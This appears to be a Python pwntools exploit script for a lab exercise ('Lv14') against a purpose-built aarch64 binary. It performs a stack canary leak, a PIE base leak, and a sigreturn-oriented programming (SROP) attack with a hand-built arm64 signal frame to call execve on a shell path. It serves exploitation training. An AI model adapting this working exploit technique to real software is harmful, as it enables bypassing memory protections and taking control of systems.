"""SROP。rt_sigreturn で全レジスタを復元して execve（Lv14）。"""

from .common import *

from . import marker as stage_marker

MAX_ATTEMPTS = 20
__NR_EXECVE = 221
# Linux arm64 UAPI (`arch/arm64/include/uapi/asm/sigcontext.h`, `sigframe_dump.c` で実測照合。T157)
SIGCTX_REGS = 312
SIGCTX_SP = 560
SIGCTX_PC = 568
SIGCTX_PSTATE = 576
SIGCTX_RESERVED = 584
SIGCTX_RESERVED_SIZE = 4096
FPSIMD_OFF = 592
FPSIMD_MAGIC = 0x46508001
FPSIMD_SIZE = 528


def sigframe_aarch64(pc: int, sp: int, regs: dict) -> bytes:
    """aarch64 の rt_sigframe を組む（カーネル UAPI 定義と `sigframe_dump.c` 実測で確定した配置）。

      frame+304  sigcontext.fault_address
      frame+312  regs[0..30]（x0 が 312、x30 が 552）
      frame+560  sp
      frame+568  pc
      frame+576  pstate
      frame+584  __reserved[4096]（先頭+8=592 に fpsimd_context が要る）

    ここが今回いちばん詰まったところ。ucontext の大きさを 168 と勘違いすると全体が 8 バイトずれ、
    pc は合っているのに実行すると SEGV_ACCERR になる。さらに予約域の fpsimd_context
    （magic 0x46508001, size 528）が無いと、カーネルは不正なフレームとして落とす。
    """
    f = bytearray(SIGCTX_RESERVED + SIGCTX_RESERVED_SIZE)
    for r, v in regs.items():
        off = SIGCTX_REGS + 8 * r
        f[off:off + 8] = p64(v)
    f[SIGCTX_SP:SIGCTX_SP + 8] = p64(sp)
    f[SIGCTX_PC:SIGCTX_PC + 8] = p64(pc)
    f[SIGCTX_PSTATE:SIGCTX_PSTATE + 8] = p64(0)
    f[FPSIMD_OFF:FPSIMD_OFF + 4] = p32(FPSIMD_MAGIC)
    f[FPSIMD_OFF + 4:FPSIMD_OFF + 8] = p32(FPSIMD_SIZE)
    return bytes(f)

def _stack_ranges(pid: int) -> list[tuple[int, int]]:
    """スタック候補のアドレス範囲。ネイティブでは `[stack]`、qemu では無名 `rw-p` 領域も含む。"""
    from aarch64qemu import HOST_IS_AARCH64

    ranges = []
    with open(f"/proc/{pid}/maps") as fp:
        for line in fp:
            parts = line.split()
            lo_s, hi_s = parts[0].split("-")
            if "[stack]" in line:
                if HOST_IS_AARCH64:
                    return [(int(lo_s, 16), int(hi_s, 16))]
            elif not HOST_IS_AARCH64 and len(parts) == 5 and parts[1].startswith("rw"):
                lo, hi = int(lo_s, 16), int(hi_s, 16)
                if hi - lo >= 0x100000:
                    ranges.append((lo, hi))
    return ranges


def main() -> bool:
    """SROP。x8 = 139 で rt_sigreturn を呼び、フレームから x0/x1/x2/x8/pc を復元して execve。"""
    elf = ELF(binary("hello_aarch64_big"), checksec=False)
    sigret = elf.symbols["gadget_sigreturn"]

    for attempt in range(1, MAX_ATTEMPTS + 1):
        io = process(binary("hello_aarch64_big"), stdout=PIPE)
        try:
            stack_ranges = _stack_ranges(io.pid)

            # 1 段目: buf[256] + canary[0]=0x41 を送って canary[1..7] と保存 x29 を漏らす
            io.send(b"A" * 256 + b"\x41")
            leak = recv_leak(io)[257:]
            # 39/40bit VA（5B）と 48bit VA（6B）の両方を受ける
            if len(leak) < 12:
                continue
            canary = b"\x00" + leak[:7]
            x29 = int.from_bytes(leak[7:13], "little")       # buf+280（有効なスタック）
            if not any(lo <= x29 < hi for lo, hi in stack_ranges):
                continue

            # 2 段目: canary と保存 x29 を埋めて戻り先（main 内）を漏らし PIE ベースを逆算
            io.send(b"A" * 256 + b"\x41" + canary[1:] + b"B" * 8)
            l2 = recv_leak(io)[272:]
            if len(l2) < 5:
                continue
            pie = pie_from_ret(elf, int.from_bytes(l2[:6], "little"))
            if pie & 0xFFF or pie == 0:
                continue

            # 3 段目: rt_sigreturn 後の sigframe で execve(binsh, argv_lv14, NULL) を復元
            frame = sigframe_aarch64(
                pc=pie + elf.symbols["gadget_syscall"],
                sp=x29,
                regs={0: pie + elf.symbols["binsh"],
                      1: pie + elf.symbols["argv_lv14"],
                      2: 0,
                      8: __NR_EXECVE},
            )
            payload = b"A" * 256 + canary + b"B" * 8 + p64(pie + sigret) + frame
            log.success(f"pie={pie:#x} sp={x29:#x} frame={len(frame)} バイト (attempt {attempt})")
            io.send(payload)
            io.shutdown("send")
            out = io.recvall(timeout=5).decode(errors="replace")
            print(out[-OUT_TAIL:])
            return stage_marker(14) in out
        finally:
            io.close()
    log.failure(f"{MAX_ATTEMPTS} 回試しても SROP リーク／検証を完走できなかった")
    return False


def run() -> bool:
    return main()
